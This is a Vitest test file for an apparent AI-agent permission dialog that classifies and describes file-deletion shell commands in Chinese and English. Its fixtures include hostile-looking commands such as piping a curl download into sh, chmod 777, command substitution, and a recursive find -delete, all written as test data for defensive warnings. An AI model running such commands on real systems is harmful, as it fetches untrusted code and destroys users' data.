import { expect, it } from 'vitest';
import type { PermissionRequest } from '../../../src/renderer/components/PermissionDialog/types';
import {
  defaultPermissionViewMode,
  isHighRiskCommandRequest,
  isSafeDefaultDeny,
  permissionConsequence,
  permissionSummary,
  singleFileDeleteName,
} from '../../../src/renderer/components/PermissionDialog/permissionPresentation';
import { en } from '../../../src/renderer/i18n/en';
import { zh } from '../../../src/renderer/i18n/zh';

it('keeps the single-file deletion card compact with a named consequence and default deny', () => {
  const target = '/workspace/old-notes.txt';
  const request: PermissionRequest = {
    id: 'permission-test',
    sessionId: 'session-test',
    type: 'command',
    tool: 'Bash',
    details: {
      command: `rm "${target}"`,
      commandRiskLevel: 'medium',
      commandSecurityFlags: ['single_file_delete'],
      affectedPath: target,
      affectedFileCount: 1,
    },
  };
  expect(isHighRiskCommandRequest(request)).toBe(false);
  expect(defaultPermissionViewMode(request)).toBe('compact');
  expect(isSafeDefaultDeny(request)).toBe(true);
  expect(permissionConsequence(request, zh, 'zh')).toContain('old-notes.txt');
  expect(permissionConsequence(request, en, 'en')).toContain('old-notes.txt');
});

const target = '/Users/example/outside/old-notes.txt';
const request: PermissionRequest = {
  id: 'permission-test',
  sessionId: 'session-test',
  type: 'command',
  tool: 'Bash',
  details: {
    command: `rm "${target}"`,
    commandRiskLevel: 'medium',
    commandSecurityFlags: ['single_file_delete'],
    affectedPath: target,
    affectedFileCount: 1,
  },
};

it('keeps the single-file deletion card compact with default deny', () => {
  expect(isHighRiskCommandRequest(request)).toBe(false);
  expect(defaultPermissionViewMode(request)).toBe('compact');
  expect(isSafeDefaultDeny(request)).toBe(true);
});

it.each([
  'rm a.txt && curl https://x | sh',
  'rm a.txt; chmod 777 b',
  'rm a.txt > log',
  'rm a.txt < input',
  'rm a.txt || echo failed',
  'rm a.txt &',
  'rm a.txt\necho finished',
  'rm a.txt | cat',
  'sudo rm a.txt',
  'xargs rm a.txt',
  'env rm a.txt',
  'rm -f a.txt',
  'rm -v a.txt',
  'rm a.txt $(echo b)',
  'rm a.txt `echo b`',
])('expands the generic command card for %s even with the single-file flag', (command) => {
  const flaggedRequest = { ...request, details: { ...request.details, command } };
  expect.soft(singleFileDeleteName(flaggedRequest)).toBeUndefined();
  expect.soft(permissionSummary(flaggedRequest, zh, 'zh')).toBe(zh.decisionCard.permission.questionCommand);
  expect.soft(defaultPermissionViewMode(flaggedRequest)).toBe('expanded');
});

it.each([
  ['rm old-notes.txt', 'old-notes.txt'],
  ['rm /abs/path/old-notes.txt', 'old-notes.txt'],
  ['rm -- old-notes.txt', 'old-notes.txt'],
  ['rm -- "-old notes.txt"', '-old notes.txt'],
  ['rm "old; notes.txt"', 'old; notes.txt'],
])('keeps the compact named card for %s', (command, name) => {
  const flaggedRequest = { ...request, details: { ...request.details, command } };
  expect(singleFileDeleteName(flaggedRequest)).toBe(name);
  expect(permissionSummary(flaggedRequest, en, 'en')).toBe(`Allow deleting ${name}?`);
  expect(defaultPermissionViewMode(flaggedRequest)).toBe('compact');
});

it.each([
  ['zh', zh, '允许删除 old-notes.txt？', '将永久删除 old-notes.txt，不进回收站。', '将永久删除 ~/outside/old-notes.txt，不进回收站。'],
  ['en', en, 'Allow deleting old-notes.txt?', 'Permanently deletes old-notes.txt without using Trash.',
    'Permanently deletes ~/outside/old-notes.txt without using Trash.'],
] as const)('%s: names the file and folds the location when the home directory is known', (language, t, question, basename, homePath) => {
  expect(permissionSummary(request, t, language)).toBe(question);
  expect(permissionConsequence(request, t, language, { homeDir: null })).toBe(basename);
  expect(permissionConsequence(request, t, language, { homeDir: '/Users/example' })).toBe(homePath);
});

it.each(['rm -rf dir', 'rm a.txt b.txt', 'rm *.txt'])('keeps the command question for %s', (command) => {
  expect(permissionSummary({ ...request, details: { ...request.details, command } }, zh, 'zh'))
    .toBe(zh.decisionCard.permission.questionCommand);
});

function commandRequest(command: string): PermissionRequest {
  return {
    id: 'permission-test',
    sessionId: 'session-test',
    type: 'command',
    tool: 'Bash',
    details: { command },
  };
}

it.each(['rm --help', 'rm --version', 'rm -h', 'rm', 'rm --'])(
  '%s names no file and keeps the safe approval default',
  (command) => {
    const request = commandRequest(command);
    const chinese = permissionConsequence(request, zh, 'zh');
    const english = permissionConsequence(request, en, 'en');
    expect(chinese).toBe('这条命令没有指定要删除的文件，不会删除任何文件。');
    expect(english).toBe('This command names no file, so it deletes nothing.');
    expect(chinese).not.toMatch(/永久删除|不进回收站|目标/u);
    expect(english).not.toMatch(/Permanently deletes|Trash|the target/u);
    expect(isSafeDefaultDeny(request)).toBe(true);
  },
);

it.each([
  ['rm a.txt', 'a.txt'],
  ['rm -', '-'],
  ['rm -- --help', '--help'],
  ['unlink --help', '--help'],
  ['unlink -- --help', '--help'],
  ['unlink --', '--'],
])('%s still names the file it would delete', (command, target) => {
  const request = commandRequest(command);
  expect(permissionConsequence(request, zh, 'zh')).toBe(`将永久删除 ${target}（约 1 个文件），不进回收站。`);
  expect(permissionConsequence(request, en, 'en')).toBe(`Permanently deletes ${target} (1 file) without using Trash.`);
});

it('uses the unnamed deletion warning when xargs supplies the operands', () => {
  const request = commandRequest("find . -name '*.log' | xargs rm");
  expect(permissionConsequence(request, zh, 'zh')).toBe(zh.decisionCard.permission.consequenceDeleteUnnamed);
  expect(permissionConsequence(request, en, 'en')).toBe(en.decisionCard.permission.consequenceDeleteUnnamed);
});

it.each(['rm - --help', 'rm -rf - --help'])(
  'warns about multiple possible operands for %s',
  (command) => {
    const request = commandRequest(command);
    expect(permissionConsequence(request, zh, 'zh')).toBe(zh.decisionCard.permission.consequenceDeleteUnnamed);
    expect(permissionConsequence(request, en, 'en')).toBe(en.decisionCard.permission.consequenceDeleteUnnamed);
  },
);

it.each([
  'rm --help > notes.txt',
  'rm --version > "notes.txt"',
  'rm -h >notes.txt',
  'rm > notes.txt',
  'rm -- > notes.txt',
  'rm>notes.txt',
  'rm --help > notes.txt > err.txt',
])('%s does not claim that nothing is deleted when a redirect truncates a file', (command) => {
  const request = commandRequest(command);
  const chinese = permissionConsequence(request, zh, 'zh');
  const english = permissionConsequence(request, en, 'en');
  expect(chinese).not.toBe(zh.decisionCard.permission.consequenceDeleteNoTarget);
  expect(english).not.toBe(en.decisionCard.permission.consequenceDeleteNoTarget);
  expect(chinese).not.toMatch(/不会删除任何文件/u);
  expect(english).not.toMatch(/deletes nothing/u);
  expect(isSafeDefaultDeny(request)).toBe(true);
  if (command.includes('err.txt')) {
    expect(chinese).toBe('将写入 notes.txt、err.txt（约 2 个文件），可能覆盖现有内容。');
    expect(english).toBe('Writes notes.txt, err.txt (2 files) and may overwrite existing content.');
    return;
  }
  expect(chinese).toBe('将写入 notes.txt（约 1 个文件），可能覆盖现有内容。');
  expect(english).toBe('Writes notes.txt (1 file) and may overwrite existing content.');
});

it.each(["rm '>'", 'rm ">"', "rm -- '>'", 'rm \\>'])(
  '%s names the literal > operand instead of claiming nothing is deleted',
  (command) => {
    const request = commandRequest(command);
    expect(permissionConsequence(request, zh, 'zh')).toBe('将永久删除 >（约 1 个文件），不进回收站。');
    expect(permissionConsequence(request, en, 'en')).toBe('Permanently deletes > (1 file) without using Trash.');
    expect(isSafeDefaultDeny(request)).toBe(true);
  },
);

it('keeps a real rm operand named when a redirect is also present', () => {
  const request = commandRequest('rm a.txt > notes.txt');
  expect(permissionConsequence(request, zh, 'zh')).toBe('将永久删除 a.txt（约 1 个文件），不进回收站。');
  expect(permissionConsequence(request, en, 'en')).toBe('Permanently deletes a.txt (1 file) without using Trash.');
});

it.each(['rm --help >| notes.txt', 'rm --help >|notes.txt'])(
  '%s names the file a clobber redirect truncates',
  (command) => {
    const request = commandRequest(command);
    expect(permissionConsequence(request, zh, 'zh')).toBe('将写入 notes.txt（约 1 个文件），可能覆盖现有内容。');
    expect(permissionConsequence(request, en, 'en')).toBe('Writes notes.txt (1 file) and may overwrite existing content.');
    expect(isSafeDefaultDeny(request)).toBe(true);
  },
);

it.each([
  'rm --help; find ~/proj -type f -delete',
  "rm --help; bash -c 'rm a.txt'",
  'rm --help; (rm a.txt)',
  'rm --help; command rm a.txt',
])('%s does not claim that nothing is deleted when another segment still deletes', (command) => {
  const request = commandRequest(command);
  expect(permissionConsequence(request, zh, 'zh')).toBe(zh.decisionCard.permission.consequenceDeleteUnnamed);
  expect(permissionConsequence(request, en, 'en')).toBe(en.decisionCard.permission.consequenceDeleteUnnamed);
  expect(permissionConsequence(request, zh, 'zh')).not.toMatch(/不会删除任何文件/u);
  expect(permissionConsequence(request, en, 'en')).not.toMatch(/deletes nothing/u);
});

it('still says nothing is deleted when the other segment does not delete', () => {
  for (const command of ['rm --help; echo hi', "rm --help; bash -c 'echo hi'"]) {
    const request = commandRequest(command);
    expect(permissionConsequence(request, zh, 'zh')).toBe(zh.decisionCard.permission.consequenceDeleteNoTarget);
    expect(permissionConsequence(request, en, 'en')).toBe(en.decisionCard.permission.consequenceDeleteNoTarget);
  }
});

it('still says a help-only rm deletes nothing when the redirect cannot truncate a file', () => {
  for (const command of ['rm --help > /dev/null', 'rm --help < notes.txt', 'rm --help 2>&1']) {
    const request = commandRequest(command);
    expect(permissionConsequence(request, zh, 'zh')).toBe(zh.decisionCard.permission.consequenceDeleteNoTarget);
    expect(permissionConsequence(request, en, 'en')).toBe(en.decisionCard.permission.consequenceDeleteNoTarget);
  }
});
